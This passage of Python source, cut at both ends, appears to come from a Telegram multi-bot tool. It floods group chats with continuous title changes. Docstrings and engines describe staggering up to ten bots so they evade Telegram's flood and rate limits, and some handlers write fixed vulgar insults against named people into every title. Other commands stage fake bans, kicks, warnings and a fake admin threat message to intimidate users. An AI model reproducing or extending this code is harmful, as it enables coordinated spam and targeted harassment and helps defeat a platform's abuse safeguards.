    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+hatnc", "💦hatnc", "/hatnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +hatnc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        return _build_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _stealth_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"🖤 💦𝐇𝐀𝐓𝐍𝐂 𝐃𝐀𝐑𝐊 𝐒𝐓𝐄𝐀𝐋𝐓𝐇 ({len(bots)} bots)\n"
        f"☠️ Dark mode · micro-jitter stealth\n"
        f"Stop: /stop"
    )


_CRY_SYMS = [
    "😭","💔","🥺","🥹","😢","😞","😔","😿","🫂","🤍",
    "ꦿ","ꪆ","ꦾ","ꦽ","ꦼ","ꪊ","ꪋ","ꪌ","ꪍ",
    "꩓","꩔","꩕","꩖","ꪗ","ꪘ","ꪙ","ꪚ","ꪛ",
    "🌧️","🌨️","❄️","🌊","💧","🫧","☁️","🌫️","🌁","🌃",
    "🕊️","🪽","🌺","🌸","🌼","💮","🤍","🩶","🩷","💫",
]

async def crync_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw = (update.message.text or "").strip()
    base = _extract_base(raw, ("+😭nc", "💦😭nc", "/😭nc", "+crync", "💦crync", "/crync"), context)
    if not base:
        return await update.message.reply_text("Usage: +😭nc <text>")

    chat_id = update.effective_chat.id
    bots = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last = [""]

    def make_name():
        s1 = random.choice(_CRY_SYMS)
        s2 = random.choice(_CRY_SYMS)
        suf = make_suffix()
        c = f"😭{s1}{base}{s2}😭{suf}"[:255]
        if c != _last[0]:
            _last[0] = c
        return c

    async def nc_loop(stop_event: asyncio.Event):
        await _steadync_engine(chat_id, bots, stop_event, make_name, 0.0)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"😭 💦😭𝐍𝐂 𝐄𝐌𝐎 𝐌𝐎𝐃𝐄 ({len(bots)} bots)\n"
        f"💔 Crying symbols · unlimited NC\n"
        f"Stop: /stop"
    )


_PERSONAL_SYMS = [
    "꒰","꒱","꒦","꒷","ꗃ","ꖰ","꙰","ꬶ","ꬷ","꧃","꧅","꧇",
    "⌇","⟦","⟧","⸨","⸩","◈","꩜","⌬","⍟","⎔","⧖",
    "🔥","💥","⚡","☄️","💀","🖤","🗡️","⚔️","💣","🌋",
    "𓂀","𓃰","𓆏","𓅓","♠","♣","⚜","🔱",
    "꫁","ꫂ","⟡","✦","◉","✧","⊹","✶","⋆",
]

def _personal_nc_name(user_txt: str, taunt: str, last: list) -> str:
    for _ in range(20):
        s1 = random.choice(_PERSONAL_SYMS)
        s2 = random.choice(_PERSONAL_SYMS)
        suf = make_suffix()
        c = f"{s1}{user_txt} {taunt}{s2}{suf}"[:255]
        if c != last[0]:
            last[0] = c
            return c
    return f"{user_txt} {taunt}{make_suffix()}"[:255]


def _make_personal_nc_handler(cmd_names, taunt: str, label: str, engine="hyperfire"):
    """
    Factory that builds a personal NC handler.
    cmd_names  — tuple of accepted prefixes e.g. ("+burnavnc","💦burnavnc","/burnavnc")
    taunt      — fixed insult embedded in every title e.g. "burnav se chud"
    label      — display name in confirmation msg
    engine     — "hyperfire" | "ghost" | "stealth" | "steady"
    """
    async def handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not update.effective_user or not is_admin(update.effective_user.id):
            return
        if not update.effective_chat or not update.message:
            return
        if not _is_primary_bot(context):
            return
        raw  = (update.message.text or "").strip()
        base = _extract_base(raw, cmd_names, context)
        if not base:
            main = cmd_names[0]
            return await update.message.reply_text(f"Usage: {main} <text>")
        chat_id = update.effective_chat.id
        bots    = [b for b in all_bot_instances if b is not None] or [context.bot]
        _last   = [""]
        def make_name():
            return _personal_nc_name(base, taunt, _last)
        if engine == "hyperfire":
            async def nc_loop(stop_event: asyncio.Event):
                await _hyperfire_engine(chat_id, bots, stop_event, make_name)
        elif engine == "ghost":
            async def nc_loop(stop_event: asyncio.Event):
                await _ghost_burn_engine(chat_id, bots, stop_event, make_name)
        elif engine == "stealth":
            async def nc_loop(stop_event: asyncio.Event):
                await _stealth_engine(chat_id, bots, stop_event, make_name)
        else:
            async def nc_loop(stop_event: asyncio.Event):
                await _steadync_engine(chat_id, bots, stop_event, make_name, 0.0)
        await task_controller.start_task(chat_id, "nc", nc_loop)
        preview = make_name()
        await update.message.reply_text(
            f"💦 {label} NC 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
            f"📝 Preview: {preview[:80]}\n"
            f"Stop: /stop"
        )
    return handler


DRACOnc_handler = _make_personal_nc_handler(
    cmd_names=("+draconc", "💦draconc", "/draconc"),
    taunt="༶•┈┈⛧𝑫𝑹𝑨𝑪𝑶 𝑺𝑬 𝑪𝑯𝑼𝑫┈♛",
    label="𝐃𝐑𝐀𝐂𝐎",
    engine="hyperfire",
)

kentonc_handler = _make_personal_nc_handler(
    cmd_names=("+zexxync", "💦zenoc", "/zenoc"),
    taunt="༶•┈┈𝑫𝑹𝑨𝑪𝑶  𝑺𝑬 𝑪𝑼𝑫┈♛",
    label="𝐃𝐑𝐀𝐂𝐎",
    engine="ghost",
)

cr7nc_handler = _make_personal_nc_handler(
    cmd_names=("+zenonc", "💦zeno", "/zeno"),
    taunt="༶•┈┈  ⛧ 𝐙𝐄𝐍𝐎 𝑲𝑨 𝑭𝑶𝑶𝑻𝑩𝑶𝑳𝑳 𝑻𝑴𝑲 𝑩𝑯𝑶𝑺𝑫𝑬 𝑴𝑬┈♛",
    label="𝐙𝐄𝐍𝐎",
    engine="stealth",
)


async def tripnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +tripnc <text>
    ────────────────────────────────────────────────────────────
    TRIO ROTATE NC — the smoothest, most constant NC mode.

    Bots are split into trios: [Bot1,2,3] [Bot4,5,6] [Bot7,8,9] …
    Each trio starts with a 2.5 s stagger so flood windows NEVER overlap.
    When one trio slows down near its rate limit, the next trio is already
    running at full speed. Short floods (≤8 s) are ghost-skipped.
    Result: NC looks completely constant — no visible flood gap ever.
    ────────────────────────────────────────────────────────────
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw  = (update.message.text or "").strip()
    base = _extract_base(raw, ("+tripnc", "💦tripnc", "/tripnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +tripnc <text>")

    chat_id = update.effective_chat.id
    bots    = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last   = [""]
    n_trios = max(1, (len(bots) + 2) // 3)

    def make_name():
        return _build_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _trio_rotate_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"🔄 💦𝐓𝐑𝐈𝐏𝐍𝐂 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots · {n_trios} trios)\n"
        f"⚡ Staggered flood windows → seamless constant NC\n"
        f"🛡 Short floods ghost-skipped · Rate limit pre-empted\n"
        f"Stop: /stop"
    )


async def ultranc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +ultranc <text>
    ════════════════════════════════════════════════════════════
    ULTRA NC — Combines every flood bypass technique:

    ⚡ Fire-and-forget pipeline (no wait between renames)
    🔄 Trio stagger (1.5 s) — flood windows never overlap
    👻 Ghost mode — floods ≤ 20 s skipped (10-40 ms jitter)
    🛡  Pre-emptive guard at 12 renames/min before hard limit
    🎨 4 rotating name templates — every rename looks unique
       (3 symbol pools × 4 templates = insane variety)

    10 bots split into 4 trios. Each trio fires independently.
    At any moment, 6-9 bots are naming at full speed.
    Flood laga hi nahi — ya laga to kisi ne notice nahi kiya.
    ════════════════════════════════════════════════════════════
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw  = (update.message.text or "").strip()
    base = _extract_base(raw, ("+ultranc", "💦ultranc", "/ultranc"), context)
    if not base:
        return await update.message.reply_text("Usage: +ultranc <text>")

    chat_id = update.effective_chat.id
    bots    = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last   = [""]
    n_trios = max(1, (len(bots) + 2) // 3)

    def make_name():
        return _ultra_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _ultra_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"⚡ 💦𝐔𝐋𝐓𝐑𝐀𝐍𝐂 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots · {n_trios} trios)\n"
        f"🔥 Fire-and-forget pipeline enabled\n"
        f"👻 Ghost mode: floods ≤20s are skipped\n"
        f"🛡 Rate guard: pre-emptive slow at 12/min\n"
        f"🎨 4 template rotation — infinite variety\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Stop: /stop"
    )


async def pairnc_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    +pairnc <text>
    ════════════════════════════════════════════════════════════
    SMART PAIR ROTATION NC — Seamless, constant, flood-proof.

    10 bots → 5 pairs: [B0,B1] [B2,B3] [B4,B5] [B6,B7] [B8,B9]
    Each pair fires every 10s (2s stagger between pairs).
    ⇒ A rename lands EVERY 2 seconds — feels completely non-stop.
    ⇒ Both bots in each pair fire simultaneously → 2× success rate.
    ⇒ Zero flood: 10s/pair cycle fits perfectly in Telegram's limit.
    ⇒ Ghost mode: short floods (≤12s) skipped with micro-jitter.
    ════════════════════════════════════════════════════════════
    """
    if not update.effective_user or not is_admin(update.effective_user.id):
        return
    if not update.effective_chat or not update.message:
        return
    if not _is_primary_bot(context):
        return

    raw  = (update.message.text or "").strip()
    base = _extract_base(raw, ("+pairnc", "💦pairnc", "/pairnc"), context)
    if not base:
        return await update.message.reply_text("Usage: +pairnc <text>")

    chat_id  = update.effective_chat.id
    bots     = [b for b in all_bot_instances if b is not None] or [context.bot]
    _last    = [""]
    n_pairs  = max(1, (len(bots) + 1) // 2)

    def make_name():
        return _ultra_name(base, _last)

    async def nc_loop(stop_event: asyncio.Event):
        await _pair_rotate_engine(chat_id, bots, stop_event, make_name)

    await task_controller.start_task(chat_id, "nc", nc_loop)
    await update.message.reply_text(
        f"👥 💦𝐏𝐀𝐈𝐑𝐍𝐂 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots · {n_pairs} pairs)\n"
        f"⚡ Har 1s mein pair fire + 2× burst = ultra speed\n"
        f"🔥 Dono bots ek saath → 2× success rate\n"
        f"👻 Ghost mode: floods ≤20s silently skip\n"
        f"🔄 5s cycle per pair → fast + flood-proof\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"Stop: /stop"
    )


# ═══════════════════════════════════════════════════════
#  FONT STYLE UTILITIES
# ═══════════════════════════════════════════════════════

def _make_font_map(upper_start, lower_start, digit_start=None):
    m = {}
    for i in range(26):
        m[chr(ord('A') + i)] = chr(upper_start + i)
        m[chr(ord('a') + i)] = chr(lower_start + i)
    if digit_start:
        for i in range(10):
            m[chr(ord('0') + i)] = chr(digit_start + i)
    return m

_BOLD_MAP       = _make_font_map(0x1D400, 0x1D41A, 0x1D7CE)
_ITALIC_MAP     = _make_font_map(0x1D608, 0x1D622)
_CURSIVE_MAP    = _make_font_map(0x1D4D0, 0x1D4EA)
_BUBBLE_UPPER   = "ⒶⒷⒸⒹⒺⒻⒼⒽⒾⒿⓀⓁⓂⓃⓄⓅⓆⓇⓈⓉⓊⓋⓌⓍⓎⓏ"
_BUBBLE_LOWER   = "ⓐⓑⓒⓓⓔⓕⓖⓗⓘⓙⓚⓛⓜⓝⓞⓟⓠⓡⓢⓣⓤⓥⓦⓧⓨⓩ"
_BUBBLE_MAP     = {chr(ord('A')+i): _BUBBLE_UPPER[i] for i in range(26)}
_BUBBLE_MAP.update({chr(ord('a')+i): _BUBBLE_LOWER[i] for i in range(26)})
_SMALLCAPS_MAP  = dict(zip("abcdefghijklmnopqrstuvwxyz",
                            "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘqʀꜱᴛᴜᴠᴡxʏᴢ"))
_FLIP_MAP       = dict(zip(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789.,!?",
    "ɐqɔpǝɟƃɥıɾʞlɯuodbɹsʇnʌʍxʎzɐqɔpǝɟƃɥıɾʞlɯuodbɹsʇnʌʍxʎz0ƖᄅƐㄣϛ9ㄥ86'˙¡¿"
))

def _apply_font(text: str, fmap: dict) -> str:
    return "".join(fmap.get(c, c) for c in text)

def _flip_text(text: str) -> str:
    return "".join(_FLIP_MAP.get(c, c) for c in reversed(text))

def _make_font_nc_handler(cmd_names: tuple, font_fn, label: str, emoji: str):
    """Factory for font-style NC handlers — same engine as randnc."""
    async def handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
        if not update.effective_user or not is_admin(update.effective_user.id):
            return
        if not update.effective_chat or not update.message:
            return
        if not _is_primary_bot(context):
            return
        raw  = (update.message.text or "").strip()
        base = _extract_base(raw, cmd_names, context)
        if not base:
            return await update.message.reply_text(f"Usage: {cmd_names[0]} <text>")
        chat_id = update.effective_chat.id
        bots    = [b for b in all_bot_instances if b is not None] or [context.bot]
        _last   = [""]
        def make_name():
            styled = font_fn(base)
            return _build_name(styled, _last)
        async def nc_loop(stop_event: asyncio.Event):
            await _steadync_engine(chat_id, bots, stop_event, make_name, 0.0)
        await task_controller.start_task(chat_id, "nc", nc_loop)
        await update.message.reply_text(
            f"{emoji} 💦{label} 𝐀𝐂𝐓𝐈𝐕𝐄 ({len(bots)} bots)\n"
            f"Preview: {font_fn(base)[:60]}\nStop: /stop"
        )
    handler.__name__ = f"{cmd_names[0].lstrip('+')}_handler"
    return handler

boldnc_handler     = _make_font_nc_handler(("+boldnc","💦boldnc"),
    lambda t: _apply_font(t, _BOLD_MAP),       "𝐁𝐎𝐋𝐃𝐍𝐂",       "🖤")
italicnc_handler   = _make_font_nc_handler(("+italicnc","💦italicnc"),
    lambda t: _apply_font(t, _ITALIC_MAP),     "𝐈𝐓𝐀𝐋𝐈𝐂𝐍𝐂",     "💫")
cursivenc_handler  = _make_font_nc_handler(("+cursivenc","💦cursivenc"),
    lambda t: _apply_font(t, _CURSIVE_MAP),    "𝐂𝐔𝐑𝐒𝐈𝐕𝐄𝐍𝐂",    "✍️")
bubblenc_handler   = _make_font_nc_handler(("+bubblenc","💦bubblenc"),
    lambda t: _apply_font(t, _BUBBLE_MAP),     "𝐁𝐔𝐁𝐁𝐋𝐄𝐍𝐂",     "🫧")
smallcapsnc_handler= _make_font_nc_handler(("+smallcapsnc","💦smallcapsnc"),
    lambda t: _apply_font(t.lower(), _SMALLCAPS_MAP), "ꜱᴍᴀʟʟᴄᴀᴘꜱɴᴄ", "🔡")
flipnc_handler     = _make_font_nc_handler(("+flipnc","💦flipnc"),
    _flip_text,                                "𝐅𝐋𝐈𝐏𝐍𝐂",       "🙃")


# ═══════════════════════════════════════════════════════
#  ANIMATED FUN COMMANDS
# ═══════════════════════════════════════════════════════

_anim_tasks: dict = {}   # chat_id → asyncio.Task  (for stopping)

async def loading_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """+loading  — animated loading bar in chat"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    msg = await update.message.reply_text("⏳ Loading…")
    bar_frames = [
        "▱▱▱▱▱▱▱▱▱▱  0%",
        "▰▱▱▱▱▱▱▱▱▱ 10%",
        "▰▰▱▱▱▱▱▱▱▱ 20%",
        "▰▰▰▱▱▱▱▱▱▱ 30%",
        "▰▰▰▰▱▱▱▱▱▱ 40%",
        "▰▰▰▰▰▱▱▱▱▱ 50%",
        "▰▰▰▰▰▰▱▱▱▱ 60%",
        "▰▰▰▰▰▰▰▱▱▱ 70%",
        "▰▰▰▰▰▰▰▰▱▱ 80%",
        "▰▰▰▰▰▰▰▰▰▱ 90%",
        "▰▰▰▰▰▰▰▰▰▰ 100% ✅",
    ]
    for frame in bar_frames:
        try:
            await msg.edit_text(f"⚡ 💦 𝐋𝐎𝐀𝐃𝐈𝐍𝐆\n{frame}")
            await asyncio.sleep(0.5)
        except Exception:
            break
    await asyncio.sleep(1)
    try:
        await msg.edit_text("✅ 💦 𝐋𝐎𝐀𝐃 𝐂𝐎𝐌𝐏𝐋𝐄𝐓𝐄!\n▰▰▰▰▰▰▰▰▰▰ 100%\n🔥 NC BOT READY 🔥")
    except Exception:
        pass

async def countdown_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """+countdown [N]  — animated countdown"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    n = 10
    if context.args:
        try: n = min(int(context.args[0]), 30)
        except ValueError: pass
    emojis = ["1️⃣","2️⃣","3️⃣","4️⃣","5️⃣","6️⃣","7️⃣","8️⃣","9️⃣","🔟"]
    msg = await update.message.reply_text(f"⏱️ 💦 𝐂𝐎𝐔𝐍𝐓𝐃𝐎𝐖𝐍: {n}")
    for i in range(n, 0, -1):
        e = emojis[i-1] if i <= 10 else f"*{i}*"
        bar = "🟥" * min(i, 10) + "⬛" * (10 - min(i, 10))
        try:
            await msg.edit_text(f"⏱️ 💦 𝐂𝐎𝐔𝐍𝐓𝐃𝐎𝐖𝐍\n{bar}\n{e} {i} seconds left…")
            await asyncio.sleep(1)
        except Exception:
            break
    try:
        await msg.edit_text("💥 💦 𝐁𝐎𝐎𝐌! TIME'S UP! 🔥\n🟩🟩🟩🟩🟩🟩🟩🟩🟩🟩\n0️⃣ DONE!")
    except Exception:
        pass

async def typewrite_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """+typewrite <text>  — types text letter by letter"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    raw  = (update.message.text or "").strip()
    base = _extract_base(raw, ("+typewrite","💦typewrite"), context)
    if not base:
        return await update.message.reply_text("Usage: +typewrite <text>")
    msg = await update.message.reply_text("✍️")
    typed = ""
    for ch in base:
        typed += ch
        cursor = "▌" if len(typed) % 2 == 0 else " "
        try:
            await msg.edit_text(f"✍️ {typed}{cursor}")
            await asyncio.sleep(0.12)
        except Exception:
            pass
    try:
        await msg.edit_text(f"✅ {typed}")
    except Exception:
        pass

async def spinner_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """+spinner  — spinning animation for 5 seconds"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    frames = ["⠋","⠙","⠹","⠸","⠼","⠴","⠦","⠧","⠇","⠏"]
    labels = ["NC BOT","💦 BEAST","🔥 FIRE","⚡ ULTRA","💀 VOID","👑 DIVINE"]
    msg = await update.message.reply_text("⠋")
    for i in range(30):
        f = frames[i % len(frames)]
        l = labels[(i // 5) % len(labels)]
        try:
            await msg.edit_text(f"{f} {l} {f}")
            await asyncio.sleep(0.2)
        except Exception:
            break
    try:
        await msg.edit_text("✅ 💦 NC BOT — FULLY LOADED")
    except Exception:
        pass

async def glitch_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """+glitch <text>  — glitching text animation"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    raw  = (update.message.text or "").strip()
    base = _extract_base(raw, ("+glitch","💦glitch"), context)
    if not base:
        return await update.message.reply_text("Usage: +glitch <text>")
    glitch_chars = "̴̵̶̷̸̡̢̧̨̩̪̫̬̭̮̯̰̱̲̳"
    msg = await update.message.reply_text(base)
    for round_ in range(8):
        corrupted = ""
        for ch in base:
            if random.random() < 0.4:
                corrupted += ch + random.choice(glitch_chars)
            else:
                corrupted += ch
        glitch_wrap = random.choice(["⚡","💀","🔥","👁️","💢","⛔"])
        try:
            await msg.edit_text(f"{glitch_wrap} {corrupted} {glitch_wrap}")
            await asyncio.sleep(0.18)
        except Exception:
            break
    try:
        await msg.edit_text(f"⚡ {base} ⚡")
    except Exception:
        pass


# ═══════════════════════════════════════════════════════
#  ANIMATED TROLLING COMMANDS
# ═══════════════════════════════════════════════════════

def _get_mention(update: Update, context) -> str:
    """Extract @mention from args or replied user."""
    if context.args:
        return context.args[0] if context.args[0].startswith("@") else f"@{context.args[0]}"
    if update.message and update.message.reply_to_message and update.message.reply_to_message.from_user:
        u = update.message.reply_to_message.from_user
        return f"@{u.username}" if u.username else u.first_name
    return "User"

async def fakeban_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/fakeban @user  — fake ban countdown animation"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    target = _get_mention(update, context)
    msg = await update.message.reply_text(f"🚨 BAN INITIATED for {target}")
    steps = [
        f"🔴 💦 𝐁𝐀𝐍 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n⚙️ Scanning profile…",
        f"🔴 💦 𝐁𝐀𝐍 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n🔎 Violations found: 3\n⏳ Preparing ban…",
        f"🔴 💦 𝐁𝐀𝐍 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n⛔ Banning in 3…",
        f"🔴 💦 𝐁𝐀𝐍 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n⛔ Banning in 2…",
        f"🔴 💦 𝐁𝐀𝐍 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n⛔ Banning in 1…",
        f"💀 𝐁𝐀𝐍 𝐄𝐗𝐄𝐂𝐔𝐓𝐄𝐃\n👤 {target} has been permanently banned.\n🚫 Cannot rejoin this group.",
    ]
    for step in steps:
        try:
            await msg.edit_text(step)
            await asyncio.sleep(1.2)
        except Exception:
            break
    await asyncio.sleep(2)
    try:
        await msg.edit_text(
            f"😂😂😂 𝐋𝐎𝐋 𝐉𝐔𝐒𝐓 𝐊𝐈𝐃𝐃𝐈𝐍𝐆! 😂😂😂\n"
            f"💦 {target} kuch nahi hua tujhe!\n"
            f"🔥 NC BOT ka trolling feature hai bhai 😂"
        )
    except Exception:
        pass

async def fakekick_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/fakekick @user  — fake kick animation"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    target = _get_mention(update, context)
    msg = await update.message.reply_text(f"👟 Preparing to kick {target}…")
    steps = [
        f"👟 💦 𝐊𝐈𝐂𝐊 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n🔎 Checking permissions…",
        f"👟 💦 𝐊𝐈𝐂𝐊 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n⚡ Permission granted!\n⏳ Kicking in 3…",
        f"👟 💦 𝐊𝐈𝐂𝐊 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n👟 Kicking in 2…",
        f"👟 💦 𝐊𝐈𝐂𝐊 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 Target: {target}\n👟 Kicking in 1…",
        f"💥 𝐊𝐈𝐂𝐊𝐄𝐃!\n{target} 💨 has left the chat.\n👋 Bye bye!",
    ]
    for step in steps:
        try:
            await msg.edit_text(step)
            await asyncio.sleep(1.2)
        except Exception:
            break
    await asyncio.sleep(2)
    try:
        await msg.edit_text(
            f"🤣 𝐅𝐀𝐊𝐄 𝐊𝐈𝐂𝐊 𝐓𝐇𝐑𝐎𝐮𝐆𝐇 😹\n"
            f"💦 {target} tu abhi bhi yahan hai LMAO\n"
            f"😂 NC BOT ne tujhe troll kiya!"
        )
    except Exception:
        pass

async def fakewarn_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/fakewarn @user  — animated warning system"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    target = _get_mention(update, context)
    reasons = ["Spamming","Being too annoying","Disturbing NC sessions","Touching grass","Breathing loud"]
    reason  = random.choice(reasons)
    msg = await update.message.reply_text(f"⚠️ Warning system activated for {target}…")
    steps = [
        f"⚠️ 💦 𝐖𝐀𝐑𝐍𝐈𝐍𝐆 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 {target}\n📝 Reason: {reason}\n⏳ Processing…",
        f"⚠️ 💦 𝐖𝐀𝐑𝐍𝐈𝐍𝐆 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 {target}\n📝 Reason: {reason}\n🔴 Warn count: 1/3",
        f"⚠️ 💦 𝐖𝐀𝐑𝐍𝐈𝐍𝐆 𝐒𝐘𝐒𝐓𝐄𝐌\n👤 {target}\n📝 Reason: {reason}\n🔴🔴 Warn count: 2/3\n⚡ Next warn = BAN!",
        f"🚨 💦 𝐅𝐈𝐍𝐀𝐋 𝐖𝐀𝐑𝐍𝐈𝐍𝐆!\n👤 {target}\n🔴🔴🔴 3/3 WARNS\n💀 BAN INCOMING…",
    ]
    for step in steps:
        try:
            await msg.edit_text(step)
            await asyncio.sleep(1.5)
        except Exception:
            break
    await asyncio.sleep(2)
    try:
        await msg.edit_text(
            f"😂 𝐀𝐑𝐄 𝐁𝐇𝐀𝐈 𝐅𝐀𝐊𝐄 𝐓𝐇𝐀! 😂\n"
            f"💦 {target} koi warn nahi hai tujhe!\n"
            f"🤡 NC BOT ka troll system — mast laga na?"
        )
    except Exception:
        pass

async def fakedm_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/fakedm @user  — fake admin DM alert"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    target = _get_mention(update, context)
    msg = await update.message.reply_text(f"📨 Sending alert to {target}…")
    steps = [
        f"📨 💦 𝐃𝐌 𝐀𝐋𝐄𝐑𝐓\n👤 {target}\n📡 Connecting to Telegram servers…",
        f"📨 💦 𝐃𝐌 𝐀𝐋𝐄𝐑𝐓\n👤 {target}\n✅ Connected!\n📝 Writing message…",
        f"📨 💦 𝐃𝐌 𝐀𝐋𝐄𝐑𝐓 — 𝐒𝐄𝐍𝐓!\n\n"
        f"Message delivered to {target}:\n"
        f"────────────────\n"
        f"⚠️ Admin Alert: You have been flagged for suspicious activity in this group. "
        f"Please contact admin within 24 hours or you will be permanently removed.\n"
        f"────────────────\n✅ Delivered",
    ]
    for step in steps:
        try:
            await msg.edit_text(step)
            await asyncio.sleep(1.5)
        except Exception:
            break
    await asyncio.sleep(3)
    try:
        await msg.edit_text(
            f"😂😂 𝐅𝐀𝐊𝐄 𝐃𝐌! 😂😂\n"
            f"💦 {target} koi DM nahi gayi tujhe!\n"
            f"🤣 NC BOT ka premium troll 😂"
        )
    except Exception:
        pass

async def matrixtroll_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """+matrix  — matrix hacking animation troll"""
    if not update.effective_user or not is_admin(update.effective_user.id): return
    if not update.message or not update.effective_chat: return
    target = _get_mention(update, context) if context.args else "this group"
    chars = "01ア イウエオカキクケコサシスセソタチツテトナニヌネノ"
    msg = await update.message.reply_text("💻 Initializing…")
    for i in range(8):
        line1 = "".join(random.choice(chars) for _ in range(16))
        line2 = "".join(random.choice(chars) for _ in range(16))
        line3 = "".join(random.choice(chars) for _ in range(16))
        progress = "█" * (i+1) + "░" * (7-i)
        try:
            await msg.edit_text(
                f"💻 💦 𝐇𝐀𝐂𝐊𝐈𝐍𝐆 𝐒𝐘𝐒𝐓𝐄𝐌\n"
                f"Target: {target}\n"
                f"`{line1}`\n`{line2}`\n`{line3}`\n"
                f"[{progress}] {(i+1)*12}%"
            )
            await asyncio.sleep(0.4)
        except Exception:
            break
    try:
        await msg.edit_text(
            f"☠️ 💦 𝐇𝐀𝐂𝐊 𝐂𝐎𝐌𝐏𝐋𝐄𝐓𝐄!\n"
            f"Target: {target}\n"
            f"[████████] 100%\n"
            f"🔓 Access granted. All data extracted.\n\n"
            f"😂 𝐉𝐔𝐒𝐓 𝐊𝐈𝐃𝐃𝐈𝐍𝐆 BRO 😂\n"
            f"NC BOT troll mode hai ye 🤣"
        )
    except Exception:
        pass


_INFERNO_SYMS  = ["🔥","🌋","💥","☄️","🌩️","🌪️","💣","🧨","♨️","🌡️","🔴","🟠","🫦","🫀","❤️‍🔥"]
_VOID_SYMS     = ["🌑","🖤","☠️","💀","🌚","🌘","👁️","🕳️","🌫️","🩸","⚫","🕷️","🕸️","🦇","🌒"]
_STORM_SYMS    = ["⚡","🌩️","🌪️","🌊","🌀","🌧️","❄️","🌨️","🌬️","🌫️","💨","🌈","🌤️","⛈️","🌦️"]
_BLOOD_SYMS    = ["🩸","💀","🗡️","⚔️","🔪","🩻","🦴","💔","❤️‍🩹","🫀","☠️","🔴","🩺","🩹","🧬"]
_DIVINE_SYMS   = ["👑","⚜","🔱","✨","💎","🌟","⭐","🌠","🏆","🪙","🌙","☀️","🌞","🌺","🕊️"]

def _make_blitz_nc_handler(cmd_names: tuple, sym_pool: list, label: str, template: int = 0):
    """
    Factory → creates a NC handler using the BLITZ ENGINE.
    template 0: {e1}{text}{e2}{suf}
    template 1: {e1}{e2}{text}{suf}
    template 2: {text}{e1}{e2}{suf}
    template 3: {e1}{e2}{text}{e1}{suf}
    """
    async def handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
